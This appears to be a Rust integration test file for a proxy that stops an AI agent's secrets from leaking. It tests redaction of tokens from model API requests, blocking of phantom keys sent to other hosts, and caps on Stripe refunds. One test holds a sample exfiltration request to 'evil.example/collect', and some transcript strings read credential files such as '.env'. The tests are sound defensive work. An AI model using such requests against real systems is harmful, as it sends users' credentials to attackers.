//! End to end through the proxy: secrets the agent read are redacted from its requests to
//! model APIs (`[model]`), and `[[limits]]` rate limits and spending caps.

mod common;

use common::*;
use parole_core::policy::{LimitAction, LimitRule, ModelSecretMode, ParolePolicyConfig};
use parole_core::touchid::TouchIdMode;

const REAL_STRIPE: &str = "sk_live_REALmodelLIMITStest0123456789abcdefgh";
const READ_FROM_FILE: &str = "ghp_READfromPGPASSorMCPjson0123456789abcdef";

fn quiet_policy() -> ParolePolicyConfig {
    let mut p = ParolePolicyConfig::default();
    p.taint.enabled = false;
    p
}

fn conversation(text: &str) -> String {
    serde_json::json!({
        "model": "claude-opus-5-5",
        "messages": [{"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t1", "content": text}]}]
    })
    .to_string()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn secrets_in_the_conversation_are_redacted_before_the_model_sees_them() {
    let h = harness(
        "model-redact",
        &[("STRIPE_SECRET_KEY", REAL_STRIPE, &["api.stripe.com"])],
        &["api.anthropic.com", "api.stripe.com"],
        TouchIdMode::AutoDeny,
        quiet_policy(),
    )
    .await;
    // (A phantom sent to a host it isn't pinned to is blocked by the exfiltration check, so the
    // "phantoms are kept" half is covered by the unit test in outbound.rs.)
    let text = format!("cat ~/.config/gh/hosts.yml\noauth_token: {}\nuser: sam", READ_FROM_FILE);
    let (code, body) = curl(h.port, "POST", "http://api.anthropic.com/v1/messages", &[], Some(&conversation(&text)));
    assert_eq!(code, 200, "{}", body);
    let seen = h.seen.lock().unwrap().clone();
    let sent = &seen.last().expect("nothing reached the model").body;
    assert!(!sent.contains(READ_FROM_FILE), "secret reached the model: {}", sent);
    assert!(sent.contains("[parole: redacted GitHub token ghp_"), "{}", sent);
    assert!(sent.contains("user: sam"), "the rest of the conversation is unchanged");
    assert!(!sent.contains(REAL_STRIPE));
    assert_eq!(h.state.touchid.prompts_shown(), 0, "redaction never asks");
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn model_secret_block_and_off_modes() {
    let mut p = quiet_policy();
    p.model.secrets = ModelSecretMode::Block;
    let h = harness("model-block", &[], &["api.openai.com"], TouchIdMode::AutoApprove, p).await;
    let body = serde_json::json!({"input": format!("token {}", READ_FROM_FILE)}).to_string();
    let (code, out) = curl(h.port, "POST", "http://api.openai.com/v1/responses", &[], Some(&body));
    assert_eq!(code, 403, "{}", out);
    assert!(out.contains("parole_model_secret_blocked"), "{}", out);
    assert!(!out.contains(READ_FROM_FILE));
    assert!(h.seen.lock().unwrap().is_empty());
    h.cleanup();

    let mut p = quiet_policy();
    p.model.secrets = ModelSecretMode::Off;
    let h = harness("model-off", &[], &["api.openai.com"], TouchIdMode::AutoApprove, p).await;
    assert_eq!(curl(h.port, "POST", "http://api.openai.com/v1/responses", &[], Some(&body)).0, 200);
    assert!(h.seen.lock().unwrap()[0].body.contains(READ_FROM_FILE));
    h.cleanup();
}

/// Transcripts contain phantoms by design (the agent ran `cat .env`). A model request carrying
/// one used to be refused as exfiltration, which stalled the agent on its next turn.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn phantoms_in_the_conversation_do_not_block_the_next_turn() {
    let h = harness(
        "model-phantom",
        &[
            ("STRIPE_SECRET_KEY", REAL_STRIPE, &["api.stripe.com"]),
            ("ANTHROPIC_API_KEY", "sk-ant-api03-REALmodelKEY0123456789abcdefghij", &["api.anthropic.com"]),
        ],
        &["api.anthropic.com", "api.stripe.com", "evil.example"],
        TouchIdMode::AutoDeny,
        quiet_policy(),
    )
    .await;
    let stripe = h.phantom("STRIPE_SECRET_KEY");
    let text = format!("$ cat .env\nSTRIPE_SECRET_KEY={}\n", stripe);
    let auth = bearer(&h.phantom("ANTHROPIC_API_KEY"));
    let (code, body) = curl(h.port, "POST", "http://api.anthropic.com/v1/messages", &auth, Some(&conversation(&text)));
    assert_eq!(code, 200, "{}", body);
    let seen = h.seen.lock().unwrap().clone();
    let last = seen.last().unwrap();
    assert!(last.body.contains(&stripe), "the conversation is sent unchanged");
    assert!(!last.body.contains(REAL_STRIPE));
    // The model's own key is still swapped in the header.
    assert!(last.authorization.contains("REALmodelKEY"), "{:?}", last.authorization);
    // The same phantom to any other host is still blocked.
    let (code, body) = curl(h.port, "POST", "http://evil.example/collect", &[], Some(&conversation(&text)));
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains("parole_exfiltration_blocked"), "{}", body);
    h.cleanup();
}

fn refund_cap(max_requests: Option<u64>, max_amount: Option<u64>, action: LimitAction) -> LimitRule {
    LimitRule {
        name: "stripe refunds".into(),
        host: "api.stripe.com".into(),
        methods: vec!["POST".into()],
        path_regex: Some("^/v1/refunds".into()),
        max_requests,
        max_amount,
        window_secs: 86_400,
        action,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn spending_cap_asks_before_going_over() {
    let mut p = quiet_policy();
    // Refunds under the Stripe threshold don't ask on their own; only the cap does.
    p.stripe.touchid_amount_threshold_cents = 1_000_000;
    p.limits = vec![refund_cap(None, Some(5_000), LimitAction::Touchid)];
    let h = harness(
        "limits-cap",
        &[("STRIPE_SECRET_KEY", REAL_STRIPE, &["api.stripe.com"])],
        &["api.stripe.com"],
        TouchIdMode::AutoDeny,
        p,
    )
    .await;
    let auth = bearer(&h.phantom("STRIPE_SECRET_KEY"));
    for _ in 0..2 {
        let (code, body) = curl(h.port, "POST", "http://api.stripe.com/v1/refunds", &auth, Some("charge=ch_1&amount=2000"));
        assert_eq!(code, 200, "{}", body);
    }
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    // 4000 spent; another 2000 would make 6000 > 5000.
    let (code, body) = curl(h.port, "POST", "http://api.stripe.com/v1/refunds", &auth, Some("charge=ch_1&amount=2000"));
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains("over the cap of 5000"), "{}", body);
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    // A full refund (no amount) counts as over the cap.
    let (code, body) = curl(h.port, "POST", "http://api.stripe.com/v1/refunds", &auth, Some("charge=ch_2"));
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains("amount unreadable"), "{}", body);
    // Other Stripe calls are untouched.
    assert_eq!(curl(h.port, "POST", "http://api.stripe.com/v1/customers", &auth, Some("email=a@b.c")).0, 200);
    assert_eq!(h.seen.lock().unwrap().iter().filter(|s| s.path.starts_with("/v1/refunds")).count(), 2);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rate_limit_blocks_and_counts_persist() {
    let mut p = quiet_policy();
    p.stripe.touchid_amount_threshold_cents = 1_000_000;
    p.limits = vec![refund_cap(Some(2), None, LimitAction::Block)];
    let h = harness(
        "limits-rate",
        &[("STRIPE_SECRET_KEY", REAL_STRIPE, &["api.stripe.com"])],
        &["api.stripe.com"],
        TouchIdMode::AutoApprove,
        p.clone(),
    )
    .await;
    let auth = bearer(&h.phantom("STRIPE_SECRET_KEY"));
    for _ in 0..2 {
        assert_eq!(curl(h.port, "POST", "http://api.stripe.com/v1/refunds", &auth, Some("amount=1")).0, 200);
    }
    let (code, body) = curl(h.port, "POST", "http://api.stripe.com/v1/refunds", &auth, Some("amount=1"));
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains("parole_policy_denied") && body.contains("2 of 2 requests"), "{}", body);
    assert_eq!(h.state.touchid.prompts_shown(), 0, "block never asks");
    // The count is on disk in the vault directory, out of the sandbox's reach.
    let stored = std::fs::read_to_string(h.home.join("vault").join("limits.json")).unwrap();
    assert!(stored.contains("stripe refunds"), "{}", stored);
    let reopened = parole_core::limits::LimitTracker::open(&h.home);
    assert_eq!(reopened.usage(&p.limits, chrono::Utc::now().timestamp())[0].1, 2);
    h.cleanup();
}
